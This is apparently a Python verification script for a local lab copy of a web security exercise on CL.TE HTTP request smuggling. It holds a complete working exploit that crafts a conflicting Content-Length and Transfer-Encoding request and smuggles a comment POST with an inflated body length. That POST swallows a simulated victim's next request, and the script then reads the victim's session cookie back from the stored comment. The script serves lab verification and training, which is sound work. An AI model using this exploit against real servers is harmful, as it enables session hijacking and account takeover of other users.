#!/usr/bin/env python3
"""
Verify: HTTP request smuggling (CL.TE) → capture the next user's request.

Mirrors the official solution with a realistic request model:
  1. Login as wiener, grab a CSRF token (attacker).
  2. POST a normal comment (comment param LAST) → works.
  3. Smuggle a comment-POST whose Content-Length > its real body. The
     back-end keeps reading the missing bytes from its connection buffer —
     those bytes are the START of the victim's request (incl. Cookie header).
  4. The victim's browser (a SEPARATE connection, like the simulated victim)
     posts a comment; the front-end routes it over the SAME shared back-end
     connection, so its head is consumed into the attacker's stored comment.
  5. View the blog post → the comment contains the victim's Cookie header.
"""
import re
import socket
import time
import urllib.parse

FRONT = ("127.0.0.1", 3400)
HOST = "academy.lvh.me:3400"


def raw_request(method, path, headers=None, body=b""):
    h = f"{method} {path} HTTP/1.1\r\nHost: {HOST}\r\n"
    for k, v in (headers or {}).items():
        h += f"{k}: {v}\r\n"
    h += f"Content-Length: {len(body)}\r\nConnection: close\r\n"
    return h.encode() + b"\r\n" + body


def send(raw: bytes) -> bytes:
    s = socket.create_connection(FRONT, timeout=8)
    s.sendall(raw)
    data = b""
    try:
        while True:
            c = s.recv(65536)
            if not c:
                break
            data += c
    except socket.timeout:
        pass
    s.close()
    return data


def parse_response(resp: bytes):
    head, _, body = resp.partition(b"\r\n\r\n")
    status = head.split(b"\r\n", 1)[0].decode()
    return status, body.decode("latin-1")


def login():
    r = send(raw_request("POST", "/login", body=urllib.parse.urlencode(
        {"username": "wiener", "password": "peter"}).encode()))
    sid = re.search(r"session=([^;]+)", r.decode("latin-1")).group(1)
    r2 = send(raw_request("GET", "/post?postId=1",
                          headers={"Cookie": f"session={sid}"}))
    _, body2 = parse_response(r2)
    csrf = re.search(r'name="csrf" value="([^"]+)"', body2).group(1)
    return sid, csrf


def victim_request():
    """The victim's browser posts a comment (their real, full request)."""
    body = urllib.parse.urlencode({
        "csrf": "victim-csrf-0000",
        "postId": "9",
        "name": "Carlos Victim",
        "email": "carlos@victim.net",
        "website": "https://carlos.example",
        "comment": "Hope the team can help me with my account.",
    }).encode()
    return (
        b"POST /post/comment HTTP/1.1\r\n"
        + f"Host: {HOST}\r\n".encode()
        + b"Content-Type: application/x-www-form-urlencoded\r\n"
        + b"Cookie: session=capture-victim\r\n"
        + b"X-Forwarded-For: 10.0.0.7\r\n"
        + f"Content-Length: {len(body)}\r\n\r\n".encode()
        + body
    )


def main():
    sid, csrf = login()
    print(f"[.] wiener logged in: session={sid}")

    # baseline: normal comment POST (comment param LAST) works
    status, _ = parse_response(send(raw_request(
        "POST", "/post/comment",
        headers={"Cookie": f"session={sid}"},
        body=urllib.parse.urlencode({
            "csrf": csrf, "postId": "2", "name": "Normal User",
            "email": "n@n.net", "website": "", "comment": "baseline",
        }).encode())))
    print(f"[.] normal comment POST -> {status}")

    # ---- the attack -------------------------------------------------------
    real = urllib.parse.urlencode({
        "csrf": csrf, "postId": "5",
        "name": "Carlos Montoya",
        "email": "carlos@normal-user.net", "website": "",
        "comment": "test",
    }).encode()
    extra = 200   # bytes of the NEXT request we want to swallow
    inner = (
        b"POST /post/comment HTTP/1.1\r\n"
        + f"Host: {HOST}\r\n".encode()
        + b"Content-Type: application/x-www-form-urlencoded\r\n"
        + f"Cookie: session={sid}\r\n".encode()
        + f"Content-Length: {len(real) + extra}\r\n\r\n".encode()
        + real
    )
    body = b"0\r\n\r\n" + inner
    outer = (
        b"POST / HTTP/1.1\r\n"
        + f"Host: {HOST}\r\n".encode()
        + b"Content-Type: application/x-www-form-urlencoded\r\n"
        + f"Content-Length: {len(body)}\r\n".encode()
        + b"Transfer-Encoding: chunked\r\n\r\n"
        + body
    )

    print("[1] attacker: smuggling POST...")
    s = socket.create_connection(FRONT, timeout=8)
    s.sendall(outer)
    time.sleep(0.5)
    try:
        while True:
            c = s.recv(65536)
            if not c:
                break
    except socket.timeout:
        pass
    s.close()

    print("[2] victim arrives from their own browser (separate connection)...")
    send(victim_request())

    # ---- retrieve ---------------------------------------------------------
    time.sleep(0.5)
    captured = False
    for attempt in range(5):
        status, body_text = parse_response(send(raw_request(
            "GET", "/post?postId=5", headers={"Cookie": f"session={sid}"})))
        pre = re.findall(r"<pre>(.*?)</pre>", body_text, re.S)
        captured = any("Cookie: session=capture-victim" in p for p in pre)
        print(f"[3] GET /post?postId=5 (try {attempt + 1}) -> {status}; "
              f"{len(pre)} comment(s); captured={captured}")
        if captured:
            for p in pre:
                if "Cookie: session" in p:
                    print("\n=== CAPTURED COMMENT ===")
                    print(p[:500])
            break
        time.sleep(0.5)

    print(f"\n[RESULT] VICTIM COOKIE CAPTURED: {captured}")


if __name__ == "__main__":
    main()